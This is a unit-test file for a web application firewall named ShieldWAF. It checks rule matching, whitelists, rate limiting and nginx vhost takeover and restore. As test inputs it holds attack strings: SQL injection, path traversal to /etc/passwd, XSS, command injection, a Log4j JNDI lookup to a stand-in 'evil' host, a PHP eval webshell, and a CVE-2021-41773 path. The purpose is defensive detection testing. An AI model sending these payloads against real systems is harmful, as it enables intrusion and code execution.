#!/usr/bin/env python3
"""ShieldWAF 单元测试：规则引擎、白名单、限流器、vhost 解析与接管还原、存储。

全部在临时目录运行，不碰系统文件，不监听固定端口。
"""
from __future__ import annotations

import os
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
TMP = tempfile.mkdtemp(prefix="shieldwaf-unit-")
os.environ.update({
    "SHIELDWAF_HOME": TMP,
    "SHIELDWAF_DATA": os.path.join(TMP, "data"),
    "SHIELDWAF_DB": os.path.join(TMP, "data", "waf.db"),
    "SHIELDWAF_TOKEN_FILE": os.path.join(TMP, "data", "token"),
    "SHIELDWAF_PID_FILE": os.path.join(TMP, "data", "shieldwafd.pid"),
    "SHIELDWAF_VHOST_DIR": os.path.join(TMP, "vhosts"),
})
sys.path.insert(0, str(ROOT))

# Windows 控制台默认 cp1252，直接 print 中文会 UnicodeEncodeError；统一把输出流切成 UTF-8。
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


from app import nginx_scan, store  # noqa: E402
from app.engine import Engine, decode_value, simulate  # noqa: E402
from app.ratelimit import RateLimiter  # noqa: E402


def check(name: str, cond: bool, detail: str = "") -> None:
    if not cond:
        raise AssertionError(f"{name} 失败: {detail}")
    print(f"[PASS] {name}")


store.init_db()
engine = Engine()

# 1) 良性请求不应被拦截 ---------------------------------------------------------
benign = [
    ("GET", "/", b"", {"user-agent": "Mozilla/5.0 (Windows NT 10.0)", "accept": "text/html"}),
    ("GET", "/index.php?id=1&page=2", b"", {"user-agent": "Mozilla/5.0"}),
    ("GET", "/search?q=%E4%BD%A0%E5%A5%BD", b"", {"user-agent": "Mozilla/5.0"}),
    ("GET", "/api/users/12345", b"", {"user-agent": "Mozilla/5.0"}),
    ("GET", "/items?sort=price&order=asc", b"", {"user-agent": "Mozilla/5.0"}),
    ("GET", "/api/health", b"", {"user-agent": "curl/7.68"}),
    ("POST", "/api/login", b'{"username":"admin","password":"secret"}', {"user-agent": "Mozilla/5.0"}),
    ("GET", "/image/logo-2024.png", b"", {"user-agent": "Mozilla/5.0"}),
    ("GET", "/docs?anchor=table", b"", {"user-agent": "Mozilla/5.0"}),
]
bad = []
for method, url, body, headers in benign:
    v = simulate(method, url, body.decode("utf-8", "replace"), headers)
    if v["action"] == "block":
        bad.append((url, v["rule_id"], v["name"]))
check("9 条良性请求不误拦", not bad, str(bad))

# 2) 常见攻击必须命中 ---------------------------------------------------------
attacks = [
    ("GET", "/item?id=1%20union%20select%201,2,3", "SQLI-001"),
    ("GET", "/?id=1' or '1'='1", "SQLI-002"),
    ("GET", "/?id=1 and sleep(5)", "SQLI-003"),
    ("GET", "/x?y=1;drop table users", "SQLI-005"),
    ("GET", "/?file=/etc/passwd", "TRAV-002"),
    ("GET", "/static/../../etc/passwd", "TRAV-001"),
    ("GET", "/search?q=<script>alert(1)</script>", "XSS-001"),
    ("GET", "/?q=<img src=x onerror=alert(1)>", "XSS-002"),
    ("GET", "/view?url=javascript:alert(document.cookie)", "XSS-003"),
    ("GET", "/?cmd=;cat /etc/passwd", "RCE-002"),
    ("GET", "/?f=php://filter/convert.base64-encode/resource=index.php", "RCE-008"),
    ("GET", "/.env", "SENS-001"),
    ("GET", "/.git/config", "SENS-001"),
    ("GET", "/backup.zip", "SENS-003"),
    ("GET", "/phpinfo.php", "SENS-004"),
    ("GET", "/", "SCAN-001"),
    ("GET", "/cgi-bin/.%2e/%2e%2e/%2e%2e/etc/passwd", "CVE-2021-41773"),
]
missed = []
for method, url, rid in attacks:
    headers = {"user-agent": "sqlmap/1.7" if rid == "SCAN-001" else "Mozilla/5.0"}
    v = simulate(method, url, "", headers)
    if v["action"] != "block":
        missed.append((url, rid, v["action"], v["rule_id"]))
check("攻击样本全部拦截", not missed, str(missed))

# 3) 大小写 / 双重编码绕过 ----------------------------------------------------
v1 = simulate("GET", "/item?id=1%2527%2520OR%2520%25271%2527%253D%25271")
check("双重 URL 编码仍能拦截", v1["action"] == "block", str(v1))
v2 = simulate("GET", "/?q=%3CScRiPt%3Ealert(1)%3C/ScRiPt%3E")
check("混合大小写 XSS 拦截", v2["action"] == "block", str(v2))
check("decode_value 解码两层", decode_value("%2527") == "'", decode_value("%2527"))

# 4) 仅记录规则不阻断（curl UA = SCAN-002 默认 log） -------------------------
v3 = simulate("GET", "/api/health", "", {"user-agent": "curl/7.68"})
check("curl UA 仅记录不拦截", v3["action"] == "log" and v3["rule_id"] == "SCAN-002", str(v3))

# 5) 请求头 / 请求体 / 方法目标 -----------------------------------------------
v4 = simulate("GET", "/", "", {"user-agent": "Mozilla/5.0", "x-api": "${jndi:ldap://evil/x}"})
check("Log4j JNDI 在请求头拦截", v4["action"] == "block" and v4["rule_id"] == "RCE-003", str(v4))
v5 = simulate("POST", "/upload", "<\x3fphp eval($_POST['x']);", {"user-agent": "Mozilla/5.0"})
check("WebShell 载荷在请求体拦截", v5["action"] == "block" and v5["rule_id"] == "RCE-006", str(v5))
v6 = simulate("TRACE", "/")
check("TRACE 方法拦截", v6["action"] == "block" and v6["rule_id"] == "PROTO-001", str(v6))

# 6) 白名单 ----------------------------------------------------------------
store.add_whitelist("ip", "10.0.0.0/8", "内网")
store.add_whitelist("path", "/api/search", "搜索接口")
store.add_whitelist("rule", "SQLI-002:/api/search", "仅豁免一条规则")
engine.reload()
v7 = simulate("GET", "/item?id=1 union select 1,2", "", {"user-agent": "Mozilla/5.0"}, ip="10.1.2.3")
check("IP/CIDR 白名单放行", v7["action"] == "pass", str(v7))
v8 = simulate("GET", "/api/search?q=<script>alert(1)</script>", "", {"user-agent": "Mozilla/5.0"})
check("路径白名单放行", v8["action"] == "pass" and "path" in (v8.get("note") or ""), str(v8))
engine.reload()
v9 = simulate("GET", "/api/logs?x=<script>alert(1)</script>", "", {"user-agent": "Mozilla/5.0"})
check("路径白名单精确前缀不误放行", v9["action"] == "block", str(v9))

# 7) 自定义规则保存 / 删除 -------------------------------------------------
store.save_rule({"rule_id": "CUSTOM-001", "name": "拦截 /secret", "category": "custom", "target": "path",
                 "pattern": r"^/secret", "action": "block", "severity": 4, "enabled": True})
engine.reload()
v10 = simulate("GET", "/secret/info", "", {"user-agent": "Mozilla/5.0"})
check("自定义规则生效", v10["action"] == "block" and v10["rule_id"] == "CUSTOM-001", str(v10))
check("内置规则不允许被删除", store.delete_rule("SQLI-001") is False)
check("自定义规则可删除", store.delete_rule("CUSTOM-001") is True)
engine.reload()
v11 = simulate("GET", "/secret/info", "", {"user-agent": "Mozilla/5.0"})
check("删除后规则不再命中", v11["action"] != "block", str(v11))

# 8) 限流器 -----------------------------------------------------------------
rl = RateLimiter()
allowed = sum(1 for _ in range(10) if rl.allow("k", rate=1, burst=3))
check("令牌桶 burst=3 只放行 3 次", allowed == 3, str(allowed))
check("滑动窗口计数", [rl.hit("h", 60) for _ in range(3)] == [1, 2, 3])
rl.reset("h")
check("reset 清空计数", rl.count("h", 60) == 0)

# 9) vhost 解析 / 接管 / 还原 -------------------------------------------------
vh = Path(TMP) / "vhosts"
vh.mkdir()
(vh / "example.com.conf").write_text(
    "server {\n"
    "    listen 80;\n"
    "    listen 443 ssl http2;\n"
    "    server_name example.com www.example.com;\n"
    "    root /www/wwwroot/example.com;\n"
    "    ssl_certificate /www/server/panel/vhost/cert/example.com/fullchain.pem;\n"
    "    ssl_certificate_key /www/server/panel/vhost/cert/example.com/privkey.pem;\n"
    "    location / { proxy_pass http://127.0.0.1:3000; }\n"
    "}\n", encoding="utf-8")
(vh / "api.example.org.conf").write_text(
    "server {\n    listen 8080;\n    server_name api.example.org;\n    root /www/wwwroot/api;\n}\n", encoding="utf-8")

sites = nginx_scan.list_sites(vh)
check("解析到 2 个站点", len(sites) == 2, str(sites))
ex = [s for s in sites if s["file"] == "example.com.conf"][0]
check("server_name 解析", ex["names"] == ["example.com", "www.example.com"], str(ex["names"]))
check("SSL 与证书路径解析", ex["ssl"] and ex["ssl_cert"].endswith("fullchain.pem"), str(ex))
check("证书映射按 SNI 主机名", nginx_scan.ssl_certs(vh).get("www.example.com", ("", ""))[0].endswith("fullchain.pem"))

res = nginx_scan.takeover(vh)
check("接管只改写 80/443 站点", res["changed"] == ["example.com.conf"] and res["skipped"] == ["api.example.org.conf"], str(res))
text = (vh / "example.com.conf").read_text(encoding="utf-8")
check("80 → 127.0.0.1:18080", "listen 127.0.0.1:18080;" in text, text[:200])
check("443 → 127.0.0.1:18443 且保留 ssl http2", "listen 127.0.0.1:18443 ssl http2;" in text, text[:300])
check("非 80/443 的 8080 不动", "listen 8080;" in (vh / "api.example.org.conf").read_text(encoding="utf-8"))
check("写入了接管标记", nginx_scan.MARKER in text)
check("备份存在", (vh / ".shieldwaf-backup" / "example.com.conf.swaf.bak").is_file())
res2 = nginx_scan.takeover(vh)
check("重复接管幂等（不再改动）", res2["changed"] == [], str(res2))
res3 = nginx_scan.restore(vh)
check("还原 1 个被改写文件", res3["restored"] == ["example.com.conf"], str(res3))
check("还原后 listen 80 回来", "\n    listen 80;" in (vh / "example.com.conf").read_text(encoding="utf-8"))
check("还原后备份清空", list((vh / ".shieldwaf-backup").glob("*.bak")) == [])
check("未接管站点计数为 0", nginx_scan.taken_over_count(vh) == 0)

print("SHIELDWAF_UNIT_TESTS_OK")
